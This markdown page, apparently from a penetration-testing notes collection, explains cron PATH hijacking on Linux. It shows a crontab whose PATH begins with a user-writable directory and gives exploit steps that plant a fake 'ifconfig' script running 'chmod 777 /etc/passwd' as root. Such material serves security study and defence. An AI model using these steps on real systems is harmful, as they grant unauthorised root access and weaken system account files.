# Cron (Path) - Path Hijacking

Path Hijacking occurs when a cron job runs a command without specifying the absolute path, relying on the environment's `PATH` variable to find the executable. If a user can control a directory that appears early in `PATH`, they can place a malicious executable with the same command name, causing the cron job to run their malicious code with elevated privileges.


## Example Cron Job Vulnerable to Path Hijacking

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/home/armour/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
*  *    * * * 	root 	ifconfig > /tmp/ip.txt
```

- Here, `ifconfig` runs without an absolute path.

- Since `/home/armour/bin` is first in the `PATH`, any executable named `ifconfig` placed there will run instead of the system `ifconfig`.


## Exploit Steps

1. Create a directory in the user's home that appears early in `PATH`:

```bash
mkdir -p /home/armour/bin
```

2. Create a malicious script named `ifconfig` in this directory:

```bash
echo 'chmod 777 /etc/passwd' > /home/armour/bin/ifconfig
```

```bash
chmod +x /home/armour/bin/ifconfig
```

3. When the cron job runs as root, it executes `/home/armour/bin/ifconfig` (the malicious script), not the system `ifconfig`.

4. The malicious script runs with root privileges, modifying sensitive files like `/etc/passwd`.

## Related
- [Cron (File Overwrite)](Cron-(File-Overwrite).md) — sibling writable-script cron abuse
- [Cron (Wildcards)](Cron-(Wildcards).md) — sibling cron wildcard injection
- [Path Hijacking Path Abusing](../Permissions-in-Linux/SUID-Privilege-Escalation/Path-Hijacking-Path-Abusing.md) — same $PATH-hijack concept for SUID
- [pspy unprivileged Linux process snooping](../pspy-unprivileged-Linux-process-snooping.md) — detect cron without root
- [Cron logs](Cron-logs.md) — find scheduled jobs in logs
